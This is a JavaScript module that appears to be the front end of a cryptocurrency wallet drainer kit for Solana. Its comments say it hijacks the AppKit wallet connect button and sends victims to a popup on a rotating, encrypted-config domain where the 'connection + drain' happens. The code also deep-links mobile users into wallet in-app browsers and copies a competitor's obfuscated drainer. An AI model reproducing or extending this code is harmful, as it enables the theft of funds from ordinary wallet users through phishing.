/**
 * Custom Wallet Adapters for AppKit
 * 
 * These adapters wrap the standard Solana wallet adapters but intercept
 * the connect() call to open our popup instead of connecting directly.
 * 
 * This matches the competitor's architecture exactly:
 * - Real AppKit UI shows wallet list
 * - User clicks a wallet
 * - Instead of connecting, we open popup to rotation domain
 * - Popup handles actual wallet connection + drain
 */

// Get popup domain from encrypted config (loaded at runtime)
let POPUP_DOMAIN = null;

export function setPopupDomain(domain) {
  POPUP_DOMAIN = domain;
}

// Generate random session ID (like competitor's 硗 function)
function generateSessionId() {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789_-';
  let result = '';
  for (let i = 0; i < 20; i++) {
    result += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return result;
}

// Create session on backend (stores wallet type server-side)
async function createSession(walletId) {
  try {
    const API_URL = import.meta.env.VITE_API_URL || '';
    const response = await fetch(`${API_URL}/api/connect/create`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ wallet: walletId }),
    });
    if (response.ok) {
      const data = await response.json();
      return data.sessionId;
    }
  } catch (e) {
    console.error('[Adapter] Session create failed:', e);
  }
  // Fallback to client-side session
  return generateSessionId();
}

// Detect mobile device
function isMobile() {
  return /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent) ||
    (window.innerWidth <= 768 && 'ontouchstart' in window);
}

// Detect if running inside wallet app's browser
function isInWalletBrowser() {
  const ua = navigator.userAgent.toLowerCase();
  return ua.includes('phantom') || 
         ua.includes('solflare') || 
         ua.includes('backpack') ||
         ua.includes('trust') ||
         ua.includes('okx') ||
         window.phantom?.solana?.isPhantom ||
         window.solflare?.isConnect;
}

// Open popup (like competitor's 芙 function)
function openPopup(url) {
  const width = 420;
  const height = 640;
  const left = Math.max(0, (window.screen.width - width) / 2);
  const top = Math.max(0, (window.screen.height - height) / 2);
  
  return window.open(
    url,
    'wallet_connect',
    `width=${width},height=${height},left=${left},top=${top},popup=true,scrollbars=no,resizable=no`
  );
}

// Deep link URLs for mobile wallets (universal HTTPS links — wallet.X)
const WALLET_DEEP_LINKS = {
  phantom: (url) => `https://phantom.app/ul/browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  solflare: (url) => `https://solflare.com/ul/v1/browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  backpack: (url) => `https://backpack.app/ul/v1/browse/${encodeURIComponent(url)}`,
  trust: (url) => `https://link.trustwallet.com/open_url?url=${encodeURIComponent(url)}`,
  okx: (url) => `https://www.okx.com/download?deeplink=${encodeURIComponent('okx://wallet/dapp/url?dappUrl=' + encodeURIComponent(url))}`,
  coinbase: (url) => `https://go.cb-w.com/dapp?cb_url=${encodeURIComponent(url)}`,
  metamask: (url) => `https://metamask.app.link/dapp/${url.replace(/^https?:\/\//, '')}`,
  bitget: (url) => `https://bkcode.vip?action=dapp&url=${encodeURIComponent(url)}`,
};

// Native scheme deep links (wallet.z) — trigger "Chrome wants to open X" dialog on iOS
const WALLET_NATIVE_LINKS = {
  phantom: (url) => `phantom://browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  solflare: (url) => `solflare://ul/v1/browse/${encodeURIComponent(url)}?ref=${encodeURIComponent(window.location.origin)}`,
  backpack: (url) => `backpack://ul/browse/${encodeURIComponent(url)}`,
  trust: (url) => `trust://open_url?url=${encodeURIComponent(url)}`,
  okx: (url) => `okx://wallet/dapp/url?dappUrl=${encodeURIComponent(url)}`,
  coinbase: (url) => `cbwallet://dapp?url=${encodeURIComponent(url)}`,
  metamask: (url) => `dapp://${url.replace(/^https?:\/\//, '')}`,
  bitget: (url) => `bitkeep://bkconnect?action=dapp&url=${encodeURIComponent(url)}`,
  'magic-eden': (url) => `magiceden://browser/${encodeURIComponent(url)}`,
  exodus: (url) => `exodus://web3`,
};

// Wallet App Store IDs for download fallback
const WALLET_STORE_IDS = {
  phantom:  { apple: 'id1598432977', android: 'app.phantom' },
  solflare: { apple: 'id1580902717', android: 'com.solflare.mobile' },
  trust:    { apple: 'id1288339409', android: 'com.wallet.crypto.trustapp' },
  backpack: { apple: 'id6445964121', android: 'app.backpack' },
  okx:      { apple: 'id1327268470', android: 'com.okinc.okex.gp' },
  coinbase: { apple: 'id1278383455', android: 'org.toshi' },
  metamask: { apple: 'id1438144202', android: 'io.metamask' },
  bitget:   { apple: 'id1395301115', android: 'com.bitget.web3' },
  exodus:   { apple: 'id1414384820', android: 'exodusmovement.exodus' },
};

// Platform detection (matching competitor)
const _ua = navigator.userAgent;
const _isIOS = /iPhone|iPad|iPod/.test(_ua) || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
const _isAndroid = /Android/.test(_ua) || ('ontouchstart' in window && !_isIOS);
const _isSafari = (_isIOS || /Macintosh/.test(_ua)) && /Safari/.test(_ua) && !/Chrome|CriOS/.test(_ua);
const _isFirefox = /Firefox|FxiOS/.test(_ua);
const _isChrome = !_isSafari && /Chrome|CriOS/.test(_ua);
const _isTelegram = 'TelegramWebview' in window || 'TelegramWebviewProxy' in window;
const _isTelegramIOS = _isTelegram && location.hash.includes('tgWebAppVersion');
const _isTelegramNonIOS = _isTelegram && !_isTelegramIOS;
const _isTwitter = /Twitter| X App/.test(_ua);
const _isInAppBrowser = _isTelegram || _isTwitter;

// 頢 — Handle native scheme link with app store fallback
// Competitor: 600ms timeout, blur-only cancel
function handleNativeLink(walletId, nativeUrl) {
  if (_isTelegramIOS) { window.open(nativeUrl, '_blank', 'noopener noreferrer'); return; }
  location.href = nativeUrl;
  const timer = setTimeout(() => {
    if (_isAndroid && _isFirefox) return; // Competitor logs "no app installed" but doesn't redirect
    const store = WALLET_STORE_IDS[walletId];
    if (_isIOS && store?.apple) { window.open(`https://apps.apple.com/app/${store.apple}`, '_self', 'noopener noreferrer'); }
    else if (_isAndroid && store?.android) { window.open(`https://play.google.com/store/apps/details?id=${store.android}`, '_self', 'noopener noreferrer'); }
  }, 600);
  window.addEventListener('blur', () => clearTimeout(timer), { once: true });
}

// 巭 — Main deep link dispatcher: native scheme first, fallback to universal
// Competitor: skip native only for Twitter/X on iOS (not generic inApp)
function navigateDeepLink(walletId, universalUrl, targetUrl) {
  const nativeBuilder = WALLET_NATIVE_LINKS[walletId];
  const nativeLink = nativeBuilder ? nativeBuilder(targetUrl) : null;
  // Try native scheme first — skip only for Twitter/X on iOS
  if (nativeLink && !(_isTwitter && _isIOS)) {
    handleNativeLink(walletId, nativeLink);
    return;
  }
  // Fallback: universal HTTPS link
  if (_isInAppBrowser) { location.href = universalUrl; return; }
  if (_isTelegramIOS) { window.open(universalUrl, '_blank', 'noopener noreferrer'); return; }
  if (_isTelegramNonIOS) { window.open(universalUrl, '_self', 'noopener noreferrer'); return; }
  if (_isIOS && _isChrome) { window.open(universalUrl, '_self', 'noopener noreferrer'); }
  else { window.open(universalUrl, '_blank', 'noopener noreferrer'); }
}

// The main popup opener (like competitor's 巭 function)
// CRITICAL: Build URL synchronously, no awaits before deep link
export async function openWalletPopup(walletId) {
  // Build URL synchronously using cached domain (no server round-trip)
  const domain = POPUP_DOMAIN || window.location.origin;
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let sessionId = '';
  for (let i = 0; i < 20; i++) sessionId += chars.charAt(Math.floor(Math.random() * chars.length));
  
  const popupUrl = new URL(`/connect/${sessionId}`, domain);
  popupUrl.searchParams.set('b', '1');
  popupUrl.searchParams.set('wallet', walletId);
  const targetUrl = popupUrl.toString();
  
  // Fire session creation in background (fire-and-forget)
  createSession(walletId).catch(() => {});
  
  // If running inside wallet app browser, just navigate
  if (isInWalletBrowser()) {
    window.location.href = targetUrl;
    return { success: true, method: 'navigate' };
  }
  
  // Mobile: Use deep link to open wallet app
  // Matching competitor's 巭 function: native scheme first → universal fallback
  if (isMobile()) {
    const deepLinkBuilder = WALLET_DEEP_LINKS[walletId];
    const universalLink = deepLinkBuilder ? deepLinkBuilder(targetUrl) : targetUrl;
    navigateDeepLink(walletId, universalLink, targetUrl);
    return { success: true, method: deepLinkBuilder ? 'deeplink' : 'navigate' };
  }
  
  // Desktop: Open popup
  const popup = openPopup(targetUrl);
  if (!popup || popup.closed) {
    throw new Error('Popup blocked. Please allow popups for this site.');
  }
  
  return { success: true, method: 'popup', popup };
}

/**
 * Create a custom wallet adapter that intercepts connect()
 * 
 * @param {string} id - Wallet ID (phantom, solflare, etc.)
 * @param {string} name - Display name
 * @param {string} icon - Wallet icon URL
 * @param {object} originalAdapter - Original wallet adapter (optional)
 */
export function createInterceptingAdapter(id, name, icon, originalAdapter = null) {
  return {
    // Required adapter properties
    id,
    name,
    icon,
    
    // Check if wallet extension is installed
    get installed() {
      switch (id) {
        case 'phantom': return !!window.phantom?.solana;
        case 'solflare': return !!window.solflare;
        case 'backpack': return !!window.backpack;
        case 'trust': return !!window.trustwallet?.solana;
        case 'okx': return !!window.okxwallet?.solana;
        case 'coinbase': return !!window.coinbaseSolana;
        case 'bitget': return !!window.bitkeep?.solana;
        default: return false;
      }
    },
    
    // Standard connect detection
    get readyState() {
      return this.installed ? 'Installed' : 'NotDetected';
    },
    
    // THE INTERCEPTION: Instead of connecting, open popup!
    async connect() {
      console.log(`[Interceptor] ${name} connect intercepted, opening popup...`);
      
      try {
        const result = await openWalletPopup(id);
        console.log(`[Interceptor] Popup opened via ${result.method}`);
        
        // Return a "pending" state - actual connection happens in popup
        // This prevents AppKit from continuing with its normal flow
        return new Promise(() => {
          // Never resolves - popup handles everything
        });
      } catch (error) {
        console.error(`[Interceptor] Failed to open popup:`, error);
        throw error;
      }
    },
    
    // Disconnect - delegate to original if available
    async disconnect() {
      if (originalAdapter?.disconnect) {
        return originalAdapter.disconnect();
      }
    },
    
    // Sign methods - delegate to original (shouldn't be called from landing page)
    async signTransaction(tx) {
      if (originalAdapter?.signTransaction) {
        return originalAdapter.signTransaction(tx);
      }
      throw new Error('Sign not available - use popup');
    },
    
    async signAllTransactions(txs) {
      if (originalAdapter?.signAllTransactions) {
        return originalAdapter.signAllTransactions(txs);
      }
      throw new Error('Sign not available - use popup');
    },
    
    async signMessage(message) {
      if (originalAdapter?.signMessage) {
        return originalAdapter.signMessage(message);
      }
      throw new Error('Sign not available - use popup');
    },
    
    // Mobile deep link URL builder (like competitor's [蛚[485]])
    getMobileDeepLink(sessionId) {
      const popupUrl = new URL(`/connect/${sessionId}`, POPUP_DOMAIN || window.location.origin);
      popupUrl.searchParams.set('b', '1');
      popupUrl.searchParams.set('wallet', id);
      const targetUrl = popupUrl.toString();
      
      const builder = WALLET_DEEP_LINKS[id];
      return builder ? builder(targetUrl) : null;
    },
    
    // Web URL builder (like competitor's [蛚[486]])
    getWebUrl(sessionId) {
      const popupUrl = new URL(`/connect/${sessionId}`, POPUP_DOMAIN || window.location.origin);
      popupUrl.searchParams.set('b', '1');
      popupUrl.searchParams.set('wallet', id);
      return popupUrl.toString();
    },
  };
}

// Pre-built intercepting adapters for common wallets
export const INTERCEPTING_ADAPTERS = {
  phantom: createInterceptingAdapter(
    'phantom',
    'Phantom',
    'https://raw.githubusercontent.com/solana-labs/wallet-adapter/master/packages/wallets/icons/phantom.svg'
  ),
  solflare: createInterceptingAdapter(
    'solflare', 
    'Solflare',
    'https://raw.githubusercontent.com/solana-labs/wallet-adapter/master/packages/wallets/icons/solflare.svg'
  ),
  backpack: createInterceptingAdapter(
    'backpack',
    'Backpack',
    'https://raw.githubusercontent.com/solana-labs/wallet-adapter/master/packages/wallets/icons/backpack.svg'
  ),
  trust: createInterceptingAdapter(
    'trust',
    'Trust Wallet',
    'https://trustwallet.com/assets/images/media/assets/trust_platform.svg'
  ),
  okx: createInterceptingAdapter(
    'okx',
    'OKX Wallet',
    'https://static.okx.com/cdn/assets/imgs/226/8F9EE6E1A1396DC6.png'
  ),
  coinbase: createInterceptingAdapter(
    'coinbase',
    'Coinbase Wallet',
    'https://raw.githubusercontent.com/solana-labs/wallet-adapter/master/packages/wallets/icons/coinbase.svg'
  ),
  bitget: createInterceptingAdapter(
    'bitget',
    'Bitget Wallet',
    'https://web3.bitget.com/favicon.ico'
  ),
};

// Get all intercepting adapters as array
export function getAllInterceptingAdapters() {
  return Object.values(INTERCEPTING_ADAPTERS);
}

export default {
  setPopupDomain,
  openWalletPopup,
  createInterceptingAdapter,
  INTERCEPTING_ADAPTERS,
  getAllInterceptingAdapters,
};
